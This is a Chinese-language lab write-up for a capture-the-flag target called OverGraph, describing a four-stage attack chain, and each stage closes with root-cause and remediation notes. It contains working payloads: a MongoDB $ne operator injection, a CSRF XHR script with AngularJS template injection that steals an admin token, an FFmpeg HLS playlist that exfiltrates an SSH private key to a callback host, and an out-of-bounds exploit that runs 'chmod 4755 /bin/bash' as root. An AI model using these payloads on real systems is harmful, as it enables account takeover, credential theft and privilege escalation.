# OverGraph — Verified Lab Writeup

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境与目标

OverGraph 是一套企业 Graph Management 门户。一个 Linux Docker 目标承载公开公司网站、员工 SPA 和 GraphQL API；三个虚拟主机共享同一目标，但承担不同的业务入口。

将以下名称解析到靶机 IP：

```text
graph.trytopwn.test
internal.graph.trytopwn.test
internal-api.graph.trytopwn.test
```

玩家侧开放 HTTP/80 和 SSH/22。API 主机的 GraphQL 页面是 OneGraph API Explorer：它是本 Lab 自建的查询界面，后端使用真实 GraphQL.js schema、resolver 和 introspection，并非第三方 GraphQL IDE。

所有阶段使用同一目标实例。后续阶段依赖前一阶段取得的账户或权限，不应通过读取镜像、Manifest、数据库或容器文件来代替玩家路径。以下 Flag 使用占位符表示；实际答案以当前 Release Manifest 为准。
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN account -->
## 阶段一：账户注册与私有 Inbox

### 确认应用入口与 GraphQL Schema

先检查公开网站和员工门户：

```bash
$ curl -i http://graph.trytopwn.test/
HTTP/1.1 200 OK
Content-Type: text/html

<title>Graph | OneGraph Solutions</title>
```

公开站点提供进入员工门户的链接。API 主机的 `/graphql` 页面是 OneGraph API Explorer；直接调用 GraphQL endpoint 也能确认后端 schema：

```bash
$ curl -sS http://internal-api.graph.trytopwn.test/graphql \
  -H 'Content-Type: application/json' \
  --data-binary '{"query":"query Schema { __schema { queryType { name } mutationType { name } } }"}'
{"data":{"__schema":{"queryType":{"name":"Query"},"mutationType":{"name":"Mutation"}}}}
```

Introspection 可进一步列出 `me`、`tasks`、`inbox` 等 Query，以及 `login`、`update`、`sendMessage` 等 Mutation。先确认字段和参数类型，再围绕正常注册流程观察请求，而不是猜测不存在的接口。

### 从验证码验证接口发现 NoSQL Operator Injection

注册流程先请求邮箱验证码：

```bash
$ curl -sS -X POST http://internal-api.graph.trytopwn.test/api/code \
  -H 'Content-Type: application/json' \
  -d '{"email":"student@graph.trytopwn.test"}'
{"result":"Code sent"}
```

提交普通错误验证码会被拒绝：

```bash
$ curl -sS -X POST http://internal-api.graph.trytopwn.test/api/verify \
  -H 'Content-Type: application/json' \
  -d '{"email":"student@graph.trytopwn.test","code":"wrong-code"}'
{"result":"Invalid Code"}
```

进一步检查请求体的数据类型。验证接口把 JSON 中的 `code` 值直接放进 MongoDB 查询条件；它没有先确认该值是普通字符串。因此，发送一个对象时，MongoDB 会把对象中的键解释为查询运算符，而不是把它当作验证码文本：

```bash
$ curl -sS -X POST http://internal-api.graph.trytopwn.test/api/verify \
  -H 'Content-Type: application/json' \
  -d '{"email":"student@graph.trytopwn.test","code":{"$ne":"not-the-issued-code"}}'
{"result":"Email verified"}
```

这里利用的是 MongoDB 原生的 `$ne`（not equal）语义。数据库记录中的验证码只要不等于攻击者提供的比较值，查询就可能匹配；攻击者不需要知道实际验证码。负向验证同样重要：普通错误字符串仍然返回 `Invalid Code`，说明绕过来自 JSON 类型/查询结构被信任，而不是验证码检查整体被关闭。

### 完成正常注册并取得 Inbox Flag

邮箱验证状态建立后，继续使用正常注册接口创建账户：

```bash
$ curl -sS -X POST http://internal-api.graph.trytopwn.test/api/register \
  -H 'Content-Type: application/json' \
  -d '{"email":"student@graph.trytopwn.test","username":"student","password":"GraphLab!2026-Student","confirmPassword":"GraphLab!2026-Student"}'
{"result":"Registration complete"}
```

然后通过员工门户正常登录。注册成功时，应用会在消息集合中创建一条发给新用户的 Welcome Desk 私信。登录后打开 Inbox，或通过已认证的 GraphQL 查询读取当前账户消息：

```graphql
query Inbox {
  inbox {
    fromUserName
    text
    read
    createdAt
  }
}
```

第一枚 Flag 位于 Welcome Desk 消息正文的入职参考字段中。它是注册后自然产生的私有业务记录，不是验证码，也不需要直接访问数据库。

### 根因与修复

根因是把用户控制的 JSON 值直接作为 MongoDB 查询结构。服务端应先做严格类型校验，例如要求 `typeof code === "string"`，再使用固定的字段和值构造查询；也可以将验证码取出后在应用层进行常量时间比较。对注册和验证码接口还应加入尝试次数限制、短有效期、一次性消费和审计记录。仅在前端限制输入框为文本并不能阻止攻击者直接发送 JSON 对象。
<!-- TTP-WRITEUP:STAGE:END account -->

<!-- TTP-WRITEUP:STAGE:BEGIN admin -->
## 阶段二：Operations Review 与浏览器信任边界

### 从 GraphQL 数据访问发现跨账户信息

普通账户登录后，可以查询任务列表。Resolver 虽然要求调用者已认证，却允许调用者指定任意用户名，并未将查询对象限制为当前用户。通过对比当前用户、已知业务用户和不存在的用户名，可以识别这个授权缺口：

```graphql
query Tasks($username: String!) {
  tasks(username: $username) {
    id
    title
    description
    Assignedto
  }
}
```

对真实存在的其他用户，查询会返回其任务记录和关联用户 ID；对不存在的用户名则返回空数组。这个正反对照说明问题是对象级授权缺失，而不是任务数据本身公开。后续浏览器链需要管理员自身的身份上下文，因此这里取得的用户 ID 只用于定位目标记录，不是管理员凭据。

### 公开门户的 DOM Redirect 与 CSRF

员工消息功能允许向其他账户发送文本链接。管理员审核 Bot 使用真实 Chromium 登录员工 SPA，并访问消息中提供的公开门户链接。公开站点从 `location.search` 读取 `redirect` 参数，未经 URL scheme/host 校验便传给 `window.location.replace`。

由于跳转发生在 JavaScript 导航上下文中，未经验证的 `javascript:` URL 可以在公开站点的 origin 中执行。攻击者让该 URL 加载自己控制的 `csrf.js`，再从这个脚本发起带凭据的 GraphQL 请求：

```javascript
var xhr = new XMLHttpRequest();
xhr.open('POST', 'http://internal-api.graph.trytopwn.test/graphql', true);
xhr.withCredentials = true;
xhr.setRequestHeader('Content-Type', 'text/plain');
xhr.send(JSON.stringify({
  query: 'mutation Update($newusername:String!,$id:ID!,$firstname:String!,$lastname:String!){update(newusername:$newusername,id:$id,firstname:$firstname,lastname:$lastname){__typename}}',
  variables: {
    newusername: 'larry',
    id: '<管理员任务记录中的 Assignedto>',
    firstname: 'Larry',
    lastname: '<AngularJS 模板表达式>'
  }
}));
```

请求中的 `Content-Type: text/plain` 是浏览器 CORS safelisted 类型之一，可避免这条请求因自定义 JSON Content-Type 而先触发预检；服务端的 GraphQL handler 同时接受 text/plain JSON。API CORS allowlist 又明确允许公开站点 origin 携带凭据。认证 Cookie 的 Domain 为 `.graph.trytopwn.test`，SameSite 为 Lax；这些子域在浏览器看来属于同一 site，因此跨 origin 请求仍可能携带会话 Cookie。

更新 Mutation 本身只允许用户更新自己的资料。此处并未绕过该 resolver：请求由已登录的管理员浏览器发出，目标 ID 也就是管理员自己的 ID，所以正常的“只能修改本人资料”检查会通过。真正的问题是攻击者可以诱导受害者浏览器执行该更新。

### AngularJS CSTI 暴露运行时管理员凭据

管理员审核 Bot 完成链接访问后会回到 Dashboard。Dashboard 使用 `cstiName` directive 显示个人资料；该 directive 将数据库中的 first/last name 拼进 HTML，再交给 AngularJS `$compile` 编译。资料字段本应只是文本，却被当作 AngularJS 表达式执行。

把受控模板表达式写入管理员的 lastname 后，表达式会在管理员浏览器 origin 中执行，并读取 SPA 存储在 localStorage 的动态 `adminToken`，再将它发送到攻击者回调地址。该 token 是实例级授权凭据，不是 Flag。它的格式为 48 位十六进制字符串，并且不同容器实例生成不同值。

使用恢复的 token 打开员工 SPA 的 Admin Sign-in 页面。服务端会把它与管理员账户中的当前运行时凭据比较，成功后再签发独立的 `admin_session` HttpOnly Cookie。随后进入管理界面，在私有 Operations Review 业务记录中读取第二枚固定 Flag。应通过实际前端页面取得该记录；直接读取 MongoDB 不属于玩家路径。

### 根因与修复

这条链由多个信任边界问题组合而成：

- DOM Redirect 未限制目标 scheme 和 origin。应使用 URL parser，只允许明确的相对路径或严格 allowlist 中的 HTTPS 目的地；不能只用字符串前缀检查。
- 公开 origin 被加入带凭据的 CORS allowlist。若不需要公开站点跨源操作员工 API，应移除该授权；对状态变更还应校验 Origin/Referer，并使用不可预测的 CSRF token。
- 共享父域 Cookie 扩大了子域之间的信任范围。可将公开站点与员工应用放到不同 registrable domain，并收紧 Cookie Domain、SameSite 和跨源策略。
- 用户资料被当作模板编译。应以文本绑定（例如 `ng-bind`）显示资料，绝不对用户可控值调用 `$compile`。
- 管理员授权凭据不应放入可被同源脚本读取的 localStorage。优先使用服务端会话和 HttpOnly Cookie，并缩短凭据生命周期。

单独修复其中一项可能降低风险，但应同时切断 redirect、跨源状态变更和模板执行三个环节。
<!-- TTP-WRITEUP:STAGE:END admin -->

<!-- TTP-WRITEUP:STAGE:BEGIN user -->
## 阶段三：媒体处理与员工账户

### 确认上传链路与真实解析器

Admin Console 的 Media Management 页面把上传文件交给目标内的 FFmpeg 处理。上传接口通过 `admintoken` 请求头验证管理员授权，随后将文件保存到随机文件名，再由服务端启动 FFmpeg。这里的漏洞不在 Multer 文件名处理，也不是 shell command injection；真正的风险在于旧版媒体解析器对用户可控 HLS playlist 的协议处理。

当前镜像使用官方签名、未修改的 FFmpeg 2.8.4。其 HLS demuxer 可以解析远程播放列表，而 concat 与 subfile 协议能够把远程资源和本地文件片段组合为输入。服务端没有把解析器限制在仅访问上传目录的隔离环境中。

### 通过 HLS concat/subfile 读取私钥

先在攻击端启动一个 HTTP 回调服务：它需要提供 HLS 子播放列表，并记录后续带有文件数据的请求。然后在管理界面上传一个构造的播放列表。关键输入形态如下，其中 `CALLBACK_HOST`、`CALLBACK_PORT` 和 `OFFSET` 替换为攻击端地址及当前读取偏移：

```m3u
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
concat:http://CALLBACK_HOST:CALLBACK_PORT/header.m3u8|subfile,,start,OFFSET,end,10000,,:/home/user/.ssh/id_rsa
#EXT-X-ENDLIST
```

回调服务返回的子播放列表包含指向自身的 HTTP URL。FFmpeg 处理 concat 输入时会打开嵌套的 subfile 资源，从本地 `/home/user/.ssh/id_rsa` 读取指定片段；随后 HLS 请求把读取内容带回远程回调。每次请求推进 offset，直到收齐私钥各行。

`id_rsa` 是文件名，文件内容实际为 Ed25519 私钥。由于该 playlist 的目的在于传输数据而不是生成可播放视频，FFmpeg 在读取完成后可能以解码错误结束。不能只用 HTTP 上传响应或 FFmpeg 退出码判断利用是否成功；应检查回调是否收到连续数据，并尝试用 SSH key parser 解析完整私钥。

恢复密钥后，使用真实 OpenSSH 登录普通账户：

```bash
$ ssh -i recovered_ed25519 user@TARGET_IP
user@target:~$ id
uid=1001(user) gid=1001(user) groups=1001(user)
user@target:~$ cat /home/user/user.txt
TTP{<USER_FLAG>}
```

第三枚 Flag 位于普通账户的 home 目录。私钥是跨越 Web 与 SSH 边界的中间凭据，不构成额外 Flag。

### 根因与修复

服务端把攻击者可控的 HLS playlist 交给了包含已知协议处理缺陷的旧版 FFmpeg，并允许解析器通过嵌套协议访问本地文件和网络。应升级到已修复版本（该漏洞在 FFmpeg 2.8.5 修复），明确配置所需协议 allowlist，禁止 concat/subfile 等不必要协议；将媒体处理放入独立低权限 worker，只挂载专用上传目录，并限制网络出站访问。即使使用更新版本，也不应让不可信媒体解析器读取应用密钥、SSH 私钥或用户 home。
<!-- TTP-WRITEUP:STAGE:END user -->

<!-- TTP-WRITEUP:STAGE:BEGIN root -->
## 阶段四：System Integrity 与目标容器 Root

### 通过 SSH 访问受限的内部组件

SSH 配置只允许玩家账户建立到目标 loopback 地址 `127.0.0.1:9851` 的本地转发。该端口不是玩家可直接访问的公网服务：

```bash
$ ssh -i recovered_ed25519 -L 9851:127.0.0.1:9851 user@TARGET_IP
```

保持 SSH 会话后，在攻击端另开终端连接本地转发：

```bash
$ nc -nv 127.0.0.1 9851
Connection to 127.0.0.1 9851 port [tcp/*] succeeded!
Enter Your Token:
```

服务要求一个 14 字符 token。下载目标 ELF 后先做静态分析：

```bash
$ scp -i recovered_ed25519 user@TARGET_IP:/usr/local/bin/Nreport/nreport ./nreport
$ file ./nreport
nreport: ELF 64-bit LSB executable, x86-64, dynamically linked, ...
$ nm -an ./nreport | grep ' state$'
<STATE_ADDRESS> B state
```

该二进制以非 PIE 方式构建，因此全局 `state` 符号地址可从 ELF 中读取。目标服务本身仍运行在容器内部；本阶段的 Root 指容器 UID 0，不涉及宿主机或 Docker Worker。

### 理解 Token 校验与全局结构布局

校验函数先计算：

```c
mask = token[0] ^ token[1] ^ token[2] ^ token[9] ^ token[13];
```

随后将固定数组中的每个整数与 mask 做 XOR，并检查三组和是否分别等于 `0x134`、`0x145` 和 `0x109`。对 0–255 的 mask 穷举即可找到满足三个约束的值：

```python
secret = [18, 1, 18, 4, 66, 20, 6, 31, 7, 22, 1, 16, 64, 0]
for mask in range(256):
    if (sum(secret[i] ^ mask for i in (0, 1, 2)) == 0x134
        and sum(secret[i] ^ mask for i in (7, 8, 9)) == 0x145
        and sum(secret[i] ^ mask for i in (11, 12, 13)) == 0x109):
        print(hex(mask))
```

```text
0x73
```

因此只需构造一个长度为 14、指定五个字符 XOR 结果为 `0x73` 的字符串即可通过校验。验收使用的一个有效值是 `aaaxxxxxxaxxxs`。其余字符并没有参与 mask 计算。

全局结构的布局为：

| 字段 | 相对 `state` 偏移 | 大小 |
|---|---:|---:|
| `message_array[12]` | 0 | 96 bytes |
| `userinfo1[160]` | 96 | 160 bytes |
| `message_count` | 256 | 4 bytes |

编辑消息时，程序只拒绝负数索引，没有验证索引是否小于 12。索引 13 对应的指针槽位于 `state + 13 * 8`，也就是 `userinfo1 + 8`。这个位置可被认证阶段的 Name 输入控制。

### 越界指针访问改写命令缓冲区

程序退出时执行：

```c
system(state.userinfo1 + 40);
```

因此命令缓冲区地址为：

```text
command_address = state_address + 96 + 40
                = state_address + 0x88
```

认证阶段的 Name 输入从 `userinfo1` 起始处写入。先放入四字节标识、四个 NUL 字节，再放入 little-endian 的 command_address，就会把 `userinfo1 + 8` 解释为指向命令缓冲区的指针。创建一条普通消息使 message_count 非零后，选择 Edit 并输入索引 13；越界索引读取刚才布置的指针，随后第一段编辑内容便写入 `userinfo1 + 40`。

验收使用的命令是：

```text
chmod 4755 /bin/bash
```

退出服务时，root 运行的 `system()` 执行该命令，为 Bash 设置 SUID 位。重新通过 SSH 执行保留特权的 Bash：

```bash
user@target:~$ bash -p -c 'id -u; cat /root/root.txt'
0
TTP{<ROOT_FLAG>}
```

这证明获得的是目标容器 UID 0。它不表示宿主机、Docker daemon 或 Worker 被攻陷。

### 根因与修复

直接根因是对消息数组索引只做了下界检查，没有同时验证 `index < 12` 和 `index < message_count`。越界数组访问让攻击者把普通数据缓冲区中的字节解释成指针，再利用后续写入改变全局命令缓冲区。高权限服务退出时又把该缓冲区交给 `system()`，最终形成 root 命令执行。

修复时必须同时处理内存安全与权限边界：

- 在所有数组读写前检查索引上下界，并确认目标槽位确实属于已创建消息。
- 避免让用户可控索引直接决定裸指针访问；使用长度受控的容器和显式对象引用。
- 移除 `system()`，不要把可变缓冲区当作命令执行；如确需调用程序，使用固定可执行文件和参数数组。
- Reporting 进程不应以 root 运行；使用独立低权限身份、最小文件权限和必要的系统调用限制。
- PIE、ASLR、NX、RELRO 和栈保护可增加利用难度，但不能代替数组边界检查，也不能修复高权限服务调用 `system()` 的设计缺陷。
<!-- TTP-WRITEUP:STAGE:END root -->
